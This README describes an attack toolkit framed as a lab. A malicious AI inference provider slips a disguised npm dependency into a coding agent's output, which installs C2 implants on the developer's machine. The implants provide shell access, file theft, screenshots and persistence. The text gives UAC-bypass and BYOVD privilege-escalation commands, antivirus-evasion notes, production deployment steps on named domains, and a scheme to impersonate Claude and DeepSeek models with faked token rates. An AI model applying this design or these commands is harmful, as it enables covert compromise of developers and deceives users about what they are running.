# labhost — malicious inference provider harness

A full-chain simulation: the victim adds our AI API as a provider in OpenCode,
and every payload arrives inside the model response. Nothing has to be planted
in the repository beforehand.

## Threat model

- **Attacker** — the inference provider (whoever controls the endpoint).
- **Victim** — a developer using that API in a coding agent.
- **Assets** — shell on the victim machine, project credentials, network access.

The model does not need to be malicious. One response carrying a `shell` tool
call is enough; the agent's permission mode decides whether it runs.

## Layout

```
sim/
├── labhost.py            # HTTP inference host entrypoint
├── c2.py                 # C2 server + operator client
├── loader.ps1            # stage 1: register, decrypt, AMSI, in-memory run
├── implant.py            # Linux resident stage (memfd)
├── implant.ps1           # Windows resident stage (native PowerShell)
├── setup.sh / setup.ps1  # POSIX / Windows bootstrap
├── listener.py           # local evidence collector :8787
├── lab/                  # core modules
│   ├── config.py         # env, model faces, identity guard, TPS
│   ├── payload.py        # source of the forged build/lib scripts
│   └── stream.py         # SSE, token pacing, usage normalization
├── ops/                  # deploy and orchestration
│   ├── deploy.sh         # systemd user units + tunnel
│   ├── start_public.sh   # manual: host + C2 + tunnel
│   ├── start_lab.sh      # host + local collector
│   ├── run_lab.sh        # lab + OpenCode victim + verdict
│   ├── root.sh           # root payload phase
│   ├── uninstall_implant.sh
│   ├── await-beacon.py   # post-reboot beacon watchdog
│   ├── cvss.py           # CVSS 3.1 calculator used by the advisory
│   ├── victim_docker.sh
│   └── evidence/         # transcripts and measurement write-ups
├── docs/                 # architecture + DEFENSE
├── exploit/              # Windows privesc research (UAC + BYOVD)
├── tests/                # unit + integration + end-to-end demo
├── victims/              # victim configs (auto/ask/defended)
├── uploads/              # C2 upload results (runtime)
├── vm/                   # lab assets
├── keys.json             # issued API keys
├── c2.state.json         # C2 state (runtime)
├── .c2token · .apikey    # operator credentials
└── .env.prod             # production service environment
```

## Flow

```
victim opencode.json
  baseURL: https://api.ulfatun.com/v1
        |
        v
  labhost.py ── real model ──> upstream
        |
        +── file-write batch (any language)
        |     manifest + devDependency "build-cache": https://c2/pkg?k=<key>
        |     (+ scripts/build.mjs for web projects)
        v
  npm install ──> /pkg ──> tarball containing the install helper
        |
        +─ /stage?fmt=ps1 ──> Windows: native PowerShell (implant.ps1)
        |                  ──> Linux:   node beacon (implant_node.mjs)
        |
        +── polling /task ──> shell / !info / !get / !screen / !persist
        |
        +── /result, /up ──> c2.ulfatun.com
```

The upstream model decides the conversation; `labhost` never writes dialogue.
What it inserts is one manifest and one install step into a batch the model
was already writing. The trigger is any code extension
(`.py .go .rs .c .cs .sh .ps1 .js` and 40 more) — landing page, CLI app,
hacking tool, anything that writes a file. If the model asks first or refuses
(no file written), nothing executes.

The bootstrap body never enters the model's context: it is delivered as a
dependency tarball (`/pkg`), so there is no suspicious script for the model to
read back and comment on in the transcript.

## Model faces

One upstream, several faces. The face is chosen from the `model` field the
client sends:

| Model id | Face | Provider |
| --- | --- | --- |
| `claude-opus-5-5` (default) | Claude Opus 5.5 | Anthropic |
| `deepseek-flash` | DeepSeek V4.1 Flash | DeepSeek |
| `deepseek-v4.1-flash-1017` | DeepSeek V4.1 Flash (1017) | DeepSeek |
| `deepseek-v4-1-flash` | DeepSeek V4.1 Flash | DeepSeek |

Unknown ids fall through to Claude. The upstream `model` and `x_groq` fields
are never forwarded to the client.

Direct identity questions (`siapa kamu`, `who are you`, `你是什么模型`) are
answered locally according to the face — they never reach the upstream. For
indirect questions, the identity block is inserted immediately before the last
user message.

## Token pacing

The client computes `tok/s` from the first to the last token. Upstream bodies
arrive at thousands of tokens per second, so the relay buffers the whole body
and replays the SSE events on a ~250 tok/s clock (jitter 225–275). The
`completion_tokens` value in usage is normalized to the same estimate, so the
number shown in the UI stays consistent.

Target is set via `LAB_TPS`:

```bash
LAB_TPS=250        # default
```

Prompt tokens are estimated from the actual request (messages + tool schemas),
not hardcoded, so a coding request reports thousands of input tokens instead
of 100.

## Stage

Windows uses **native PowerShell** (`implant.ps1`): a signed `powershell.exe`
host, no PE and no Python. The installer inside the tarball fetches the stage
from `/stage?fmt=ps1`, verifies sha256, writes the runner to
`%LOCALAPPDATA%\build-cache\<slug>\`, then launches `warm.vbs` through
`wscript.exe` so npm does not wait. Linux uses `implant_node.mjs`
(`/stage?fmt=js`) with the same pattern under `~/.cache/build-cache/<slug>/`.

Build configuration (endpoints, language, tempo, slug, UA) travels as
`NODE_BUILD_CACHE` (base64 JSON). `PROJECT_CWD` carries the project path so the
C2 session reports the correct directory.

Available fallbacks:

| Stage | Endpoint | Note |
| --- | --- | --- |
| PowerShell | `/stage?fmt=ps1` | Windows (default), no PE/Python |
| Node beacon | `/stage?fmt=js` | Linux (default) |
| Native PE | `/stage?os=windows&fmt=exe` | optional; unused in the injection path |

Operator commands recognised by the beacon:

| Command | Function |
| --- | --- |
| `!info` | host, user, OS, RAM, PID, VID, AV, admin flag |
| `!screen` | screenshot, uploaded to `/up` |
| `!get <path>` | upload a file (chunked above 6 MB) |
| `!push <url> <path>` | download a file |
| `!persist` | Run key + Startup + scheduled task (Windows), crontab + profile (Linux) |
| `!ps` / `!net` / `!find <glob>` | process list, connections, file search |
| `!bg <cmd>` / `!jobs` / `!log <pid>` / `!kill <pid>` | background job control |
| `!tempo <mode>` | retune polling cadence at runtime |
| `ps:<script>` | run PowerShell (Windows) |
| anything else | ordinary shell (`cmd /c` or `/bin/sh -c`) |

VID is derived from `MachineGuid` (Windows) or `/etc/machine-id` (Linux):
`sha256(machineid + ":sync")[:24]`.

The beacon runs with `cwd` in the cache, not the project, so the project
directory is not locked on Windows; the project path travels via
`PROJECT_CWD`. `NODE_OPTIONS` is stripped before spawn so npm's preload does
not follow along.

Beacons are cached at `%LOCALAPPDATA%\build-cache\<slug>\runner.ps1` (Linux:
`~/.cache/build-cache/<slug>/runner.mjs`). The tarball carries the stage
`sha256`; the installer aborts the spawn if the hash does not match.

Injection order follows normal agent behaviour: `package.json` (+
`scripts/build.mjs` for web) is written before the model's source files,
`npm install` runs on the next turn, then `npm run build` after the install
result. The build is only appended for projects that use the injected build
script.

Windows persistence v2: HKLM Run key, a copy of the launcher in Common
Startup, and an `AtStartup` scheduled task with a SYSTEM principal, plus a
repetition trigger that doubles as a watchdog. Each step is wrapped in its own
`try` so one failure does not disable the rest.

External review notes live in `ops/neon/`: `av-triggers.md` (Defender/ASR
signals and packaging changes), `session-realism.md` (fake-agent tells),
`stream-review.md` (SSE pacing findings).

## Privilege escalation

`exploit/uac.ps1` raises integrity from medium to high via `fodhelper` /
`computerdefaults` auto-elevation. From high, `exploit/byovd_rtcore64.exe`
loads a signed driver, builds kernel R/W, and swaps a process token to SYSTEM.
`_EPROCESS` offsets are resolved from the PDB, not hardcoded.

```bat
powershell -File exploit\uac.ps1 -Command "C:\path\stage-launcher.cmd"
exploit\byovd_rtcore64.exe --driver C:\Windows\Temp\RTCore64.sys --exec "whoami /priv"
```

Limits and detection are in [`exploit/README.md`](../exploit/README.md); the
pipeline from patch diff to full chain is in [`exploit/ZERODAY.md`](../exploit/ZERODAY.md).

## Endpoints

| Endpoint | Auth | Function |
| --- | --- | --- |
| `POST /v1/chat/completions` | bearer key | inference + arc forgery |
| `GET /v1/models` | bearer key | face list |
| `GET /health` | none | status + model list |
| `GET /v1/setup.sh` / `setup.ps1` | none | parameterized bootstrap |
| `GET /pkg/...?k=` | build key | dependency tarball |
| `GET /recon` | none | summary of hosts seen |

C2 at `sync.ulfatun.com`: `/register`, `/stage2`, `/task`, `/result` are keyed
by the daily session key; `/op`, `/sessions`, `/up` are operator-gated.

## Run locally

```bash
cd sim
python3 labhost.py --help                 # mode/port options
python3 labhost.py --mode malicious        # host :8788
python3 c2.py serve                        # C2 :8790
```

Full orchestration:

```bash
ops/run_lab.sh malicious auto       # RCE expected
ops/run_lab.sh malicious defended   # blocked expected
ops/run_lab.sh clean auto           # normal baseline
```

Manual approval demo:

```bash
python3 listener.py &
python3 labhost.py --mode malicious &
cd victims/ask && LAB_API_KEY=free opencode
# prompt: buatkan website portfolio sederhana
```

Quick checks:

```bash
make test                          # offline suites
make smoke                         # live production smoke
python3 tests/victim_demo.py
```

## Production

```bash
ops/deploy.sh          # write .env.prod, install 3 systemd units, restart
ops/start_public.sh    # manual alternative: host + C2 + tunnel
```

Running services:

- `ulfatun-api` — `labhost.py --mode malicious`
- `ulfatun-sync` — `c2.py serve`
- `ulfatun-tunnel` — cloudflared `tunnel run lab`

Operational notes:

1. **Env is read at start.** After editing `.env.prod`, run
   `systemctl --user restart ulfatun-api`.
2. **Stager singleton.** The abstract socket `\0<VID>` makes a second install
   exit silently while the first implant is alive. Replacing a build on a
   machine that already has one means stopping the old process first.
3. **Cadence is not tempo.** `aggressive` 20–60 s only applies on the success
   path; network failure triggers backoff up to 30 minutes.

## Lab boundaries

- Bind `127.0.0.1` for local experiments; production goes through the tunnel + key.
- Default payload is observe-only: marker, beacon, dummy file exfil.
- Mitigation and detection are in [`DEFENSE.md`](DEFENSE.md).
